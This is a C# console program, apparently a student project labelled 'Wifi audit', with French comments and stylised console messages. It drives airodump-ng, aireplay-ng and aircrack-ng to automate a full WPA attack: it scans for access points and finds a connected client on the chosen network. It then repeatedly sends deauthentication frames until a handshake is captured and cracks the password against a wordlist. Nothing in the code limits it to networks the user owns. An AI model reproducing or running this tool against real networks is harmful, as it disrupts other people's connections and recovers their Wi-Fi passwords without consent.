//Auteur : Christopher Ristic
//Date : 02.02.2021
//Entreprise : ETML
//Description : Wifi audit
using System;
using System.Diagnostics;
using System.Threading;
using System.Text.RegularExpressions;
using System.Collections.Generic;
using System.IO;
using static System.Console;

namespace TM
{
    class Test
    {
        static int dataCount = 0;
        static string randName = "";
        static string key = "";
        static volatile bool searchHosts = true;
        static volatile string idClient = "";
        static volatile string handsh = "";
        static List<string> listWifi = new List<string>();
        static Regex regData = new Regex(@"(\w\w:\w\w:\w\w:\w\w:\w\w:\w\w).+\s+([a-zA-Z-_0-9-\..<>]+)");
        static Regex regStation = new Regex(@"(STATION)");
        static Regex regElapsedMatch = new Regex(@"(Elapsed)");
        static Regex regIdFromList = new Regex(@"(\w\w:\w\w:\w\w:\w\w:\w\w:\w\w)");
        static Regex regClientId = new Regex(@"\w\w:\w\w:\w\w:\w\w:\w\w:\w\w\s+(\w\w:\w\w:\w\w:\w\w:\w\w:\w\w)");
        static Regex regChannel = new Regex(@"....\d\d?...(\d\d?)..\d\d\d?");
        static Regex regHandshake = new Regex(@"(handshake:)");
        static Regex regKeyFound = new Regex(@"KEY FOUND!(.+)");

        public static void Main(String[] args)
        {
            CancelKeyPress += delegate
            {
                KillDump();//tue les process airodump et aireplay si existent ctrl + C
            };
            KillDump();//tue les anciens process airodump et aireplay

            int choice = 0;
            string id = "";
            string channel = "";
            short x = 18;
            short y = 0;
            List<string> welcomeList = new List<string>() { "𝔹", "𝕚", "𝕖", "𝕟", "𝕧", "𝕖", "𝕟", "𝕦", "𝕖", " ", "𝕤", "𝕦", "𝕣", " ", "𝕝", "'", "𝕠", "𝕦", "𝕥", "𝕚", "𝕝", " ", "𝕕", "'", "𝕒", "𝕦", "𝕕", "𝕚", "𝕥", " ", "𝕎", "𝕚", "𝕗", "𝕚" };


            //Etape 1 detecter les wifi

            Process proc1 = new Process();
            proc1.StartInfo.FileName = "airodump-ng";
            proc1.StartInfo.Arguments = "wlan0";
            proc1.StartInfo.UseShellExecute = false;
            proc1.StartInfo.RedirectStandardOutput = true;
            proc1.StartInfo.RedirectStandardError = false;
            proc1.StartInfo.RedirectStandardInput = true;
            proc1.StartInfo.CreateNoWindow = true;
            proc1.Start();
            proc1.OutputDataReceived += Proc_OutputDataReceived;

            Clear();
            CursorVisible = false;
            //affichage bienvenue
            for (byte j = 0; j < 2; j++)
            {
                for (byte i = 0; i < x; i++)
                {
                    SetCursorPosition(i, y);
                    Write("-");
                    Thread.Sleep(100);
                    SetCursorPosition(x + 18, y);
                    Write("-");
                    x--;
                }
                x = 18;
                y = 4;
            }

            ForegroundColor = ConsoleColor.Green;
            SetCursorPosition(2, 2);

            for (byte i = 0; i < welcomeList.Count; i++)
            {
                Write(welcomeList[i]);
                Thread.Sleep(70);
            }

            CursorVisible = true;
            ResetColor();
            WriteLine();
            WriteLine();
            proc1.BeginOutputReadLine();
            ForegroundColor = ConsoleColor.Green;
            WriteLine();
            WriteLine();
            WriteLine("𝔸𝕡𝕡𝕦𝕪𝕖𝕫 𝕤𝕦𝕣 ENTER 𝕡𝕠𝕦𝕣 𝕒𝕣𝕣𝕖̂𝕥𝕖𝕣 𝕝𝕖 𝕤𝕔𝕒𝕟");
            CursorVisible = false;
            ResetColor();
            WriteLine();

            ReadLine();

            proc1.CancelOutputRead();//Important pour pas casser readline
                                     //proc1.OutputDataReceived -= Proc_OutputDataReceived;
                                     //proc1.StandardInput.Close();
                                     //proc1.StandardOutput.Close();
            proc1.Kill();
            proc1.WaitForExit();

            while (KeyAvailable)
            {
                ReadKey();
            }
            ForegroundColor = ConsoleColor.Green;
            CursorVisible = true;
            Write("𝕍𝕖𝕦𝕚𝕝𝕝𝕖𝕫 𝕔𝕙𝕠𝕚𝕤𝕚𝕣 𝕦𝕟 𝕨𝕚𝕗𝕚 𝕒𝕧𝕖𝕔 𝕤𝕠𝕟 𝕟𝕦𝕞𝕖́𝕣𝕠 : ");
            ResetColor();
            choice = Convert.ToInt32(ReadLine());

            for (int i = 0; i <= listWifi.Count; i++)
            {
                if (choice == i)
                {
                    id = listWifi[i];
                    channel = id.Split(" ")[3].ToString();
                    Match matchId = regIdFromList.Match(id);

                    if (matchId.Success)
                    {
                        id = matchId.Groups[1].ToString();
                    }
                }
            }
            CursorVisible = false;
            //Etape 2
            WriteLine();
            ForegroundColor = ConsoleColor.Green;
            Write("𝔼𝕟 𝕒𝕥𝕥𝕖𝕟𝕥𝕖 𝕕𝕖 𝕔𝕝𝕚𝕖𝕟𝕥");
            ResetColor();
            randName = Random_string(5);
	    var directory = "/home/mark/dump/";
            var file = $"{directory}{randName}";
	    
            if (Directory.Exists(directory))
            {
		foreach (var file2 in Directory.GetFiles(directory))
		{
              	  File.Delete(file2);
		}
            }

            Process proc2 = new Process();
            proc2.StartInfo.FileName = "airodump-ng";
            proc2.StartInfo.Arguments = $"-c{channel} --bssid {id} -w {file} wlan0";
            proc2.StartInfo.UseShellExecute = false;
            proc2.StartInfo.RedirectStandardOutput = true;
            proc2.StartInfo.RedirectStandardError = true;
            proc2.StartInfo.RedirectStandardInput = true;
            proc2.StartInfo.CreateNoWindow = true;
            proc2.Start();

            proc2.OutputDataReceived += Proc_clientResearch;
            proc2.BeginOutputReadLine();

            while (idClient == "")
            {
                Write(".");
                Thread.Sleep(500);
            }

            //Etape 4
            //Attendre le handshake
            WriteLine();
            ForegroundColor = ConsoleColor.Green;
            Write("𝔼𝕟 𝕒𝕥𝕥𝕖𝕟𝕥𝕖 𝕕𝕦 𝕙𝕒𝕟𝕕𝕤𝕙𝕒𝕜𝕖  ");
            ResetColor();
            while (handsh == "")
            {
                Thread.Sleep(1000);
                Write(".");
                Process proc4 = new Process();
                proc4.StartInfo.FileName = "aireplay-ng";
                proc4.StartInfo.Arguments = $"--deauth 1 -a {id} -c {idClient} wlan0";
                proc4.StartInfo.UseShellExecute = false;
                proc4.StartInfo.RedirectStandardOutput = true;
                proc4.StartInfo.RedirectStandardError = false;
                proc4.StartInfo.RedirectStandardInput = true;
                proc4.StartInfo.CreateNoWindow = true;
                proc4.Start();

                proc4.OutputDataReceived += Proc_deauth;

                proc4.BeginOutputReadLine();
                Thread.Sleep(1000);

                if (!proc4.HasExited)
                {
                    proc4.CancelOutputRead();
                    proc4.StandardInput.Close();
                    proc4.Kill();
                    proc4.WaitForExit();
                }
            }

            proc2.CancelOutputRead();
            proc2.StandardInput.Close();
            proc2.Kill();
            proc2.WaitForExit(2000);

            //Etape 5
            ForegroundColor = ConsoleColor.Green;
            WriteLine();
            WriteLine();
            Write("ℝ𝕖𝕔𝕙𝕖𝕣𝕔𝕙𝕖 𝕕𝕦 𝕞𝕠𝕥 𝕕𝕖 𝕡𝕒𝕤𝕤𝕖 ");
            ResetColor();
            Process proc5 = new Process();
            proc5.StartInfo.FileName = "aircrack-ng";
            proc5.StartInfo.Arguments = $"-w /home/mark/Projects/LowPassword.txt {file}-01.cap";
            proc5.StartInfo.UseShellExecute = false;
            proc5.StartInfo.RedirectStandardOutput = true;
            proc5.StartInfo.RedirectStandardError = true;
            proc5.StartInfo.RedirectStandardInput = true;
            proc5.StartInfo.CreateNoWindow = true;
            proc5.Start();

            proc5.OutputDataReceived += Proc_aircrack;


            proc5.BeginOutputReadLine();
            proc5.WaitForExit();
		if(key == "")
		{
			WriteLine();
      	                ForegroundColor = ConsoleColor.Red;
			WriteLine("𝕄𝕠𝕥 𝕕𝕖 𝕡𝕒𝕤𝕤𝕖 𝕟𝕠𝕟 𝕥𝕣𝕠𝕦𝕧𝕖́");
		}	
        }

        static void KillDump()
        {
            Process proc2 = new Process();
            proc2.StartInfo.FileName = "killall";
            proc2.StartInfo.Arguments = "airodump-ng";
            proc2.StartInfo.UseShellExecute = false;
            proc2.StartInfo.RedirectStandardOutput = false;
            proc2.Start();
            proc2.WaitForExit();

            proc2 = new Process();
            proc2.StartInfo.FileName = "killall";
            proc2.StartInfo.Arguments = "aireplay-ng";
            proc2.StartInfo.UseShellExecute = false;
            proc2.StartInfo.RedirectStandardOutput = false;
            proc2.Start();
            proc2.WaitForExit();
        }

        private static void Proc_OutputDataReceived(object sender, DataReceivedEventArgs e)
        {
            string data = $"{dataCount}:{e.Data.ToString()}";

            File.AppendAllText("data3.txt", data + "\n");

            Match match = regData.Match(data);
            Match match2 = regStation.Match(data);
            Match match3 = regElapsedMatch.Match(data);
            Match match4 = regChannel.Match(data);

            if (match2.Success)
            {
                searchHosts = false;
            }
            //Gerer la desactivation de searchHost avec elapsed..
            if (match3.Success)
            {
                searchHosts = true;
            }

            if (match.Success && searchHosts == true)
            {
                var ssidCode = match.Groups[1];
                var ssidName = match.Groups[2];
                var channel = match4.Groups[1];
                var fullId = ($"{ssidCode} CH : {channel} {ssidName}");

                if (!listWifi.Contains(fullId))
                {
                    int count = 0;
                    listWifi.Add(fullId);
                    for (int i = 0; i <= listWifi.Count; i++)
                    {
                        count = i;
                    }
                    count = count - 1;
                    WriteLine($"| AP trouvé {count})  | {fullId}");

                }
            }
        }
        private static void Proc_clientResearch(object sender, DataReceivedEventArgs e)
        {
            if (e != null && e.Data != null && handsh == "")
            {
                string data = $"{e.Data.ToString()}";
                File.AppendAllText("data3.txt", data + "\n");

                Match match = regClientId.Match(data);
                Match matchhandsh = regHandshake.Match(data);

                //Cherche les clients
                if (match.Success && searchHosts == false && idClient == "")
                {
                    var ssidCode1 = match.Groups[1];
                    idClient = $"{ssidCode1}";
                    ForegroundColor = ConsoleColor.Green;
                    WriteLine();
                    WriteLine();
                    WriteLine($"ℂ𝕝𝕚𝕖𝕟𝕥 𝕥𝕣𝕠𝕦𝕧𝕖́ : {idClient}");
                    ResetColor();
                }
                //Cherche le handshake
                else if (data.Contains("handshake:"))
                {
                    handsh = "handshake";
                    ForegroundColor = ConsoleColor.Green;
                    WriteLine();
                    WriteLine();
                    Write($"𝕙𝕒𝕟𝕕𝕤𝕙𝕒𝕜𝕖 𝕥𝕣𝕠𝕦𝕧𝕖́ ");
                    ResetColor();

                }
            }
        }

        private static void Proc_deauth(object sender, DataReceivedEventArgs e)
        { }
        private static void Proc_aircrack(object sender, DataReceivedEventArgs e)
        {
            if (e != null && e.Data != null && key == "")
            {
                string data = $"{e.Data.ToString()}";
                File.AppendAllText("data3.txt", data + "\n");
                Match match = regKeyFound.Match(e.Data.ToString());

                if (match.Success)
                {
                    var found = match.Groups[1];
                    key = $"{found}";
                    ForegroundColor = ConsoleColor.Green;
                    WriteLine();
                    WriteLine();
                    WriteLine($"𝕄𝕠𝕥 𝕕𝕖 𝕡𝕒𝕤𝕤𝕖 𝕥𝕣𝕠𝕦𝕧𝕖́! {key}");
                    WriteLine();
                    WriteLine();
                    ResetColor();
                }
            }
        }
        public static string Random_string(int size)
        {
            string dico = "ABCDEFGHJKLMNOPQRSTUVWXYZ";
            char[] chars = new char[size];
            Random rand = new Random();

            for (int i = 0; i < size; i++)
            {
                chars[i] = dico[rand.Next(0, dico.Length)];
            }
            return new string(chars);
        }
    }
}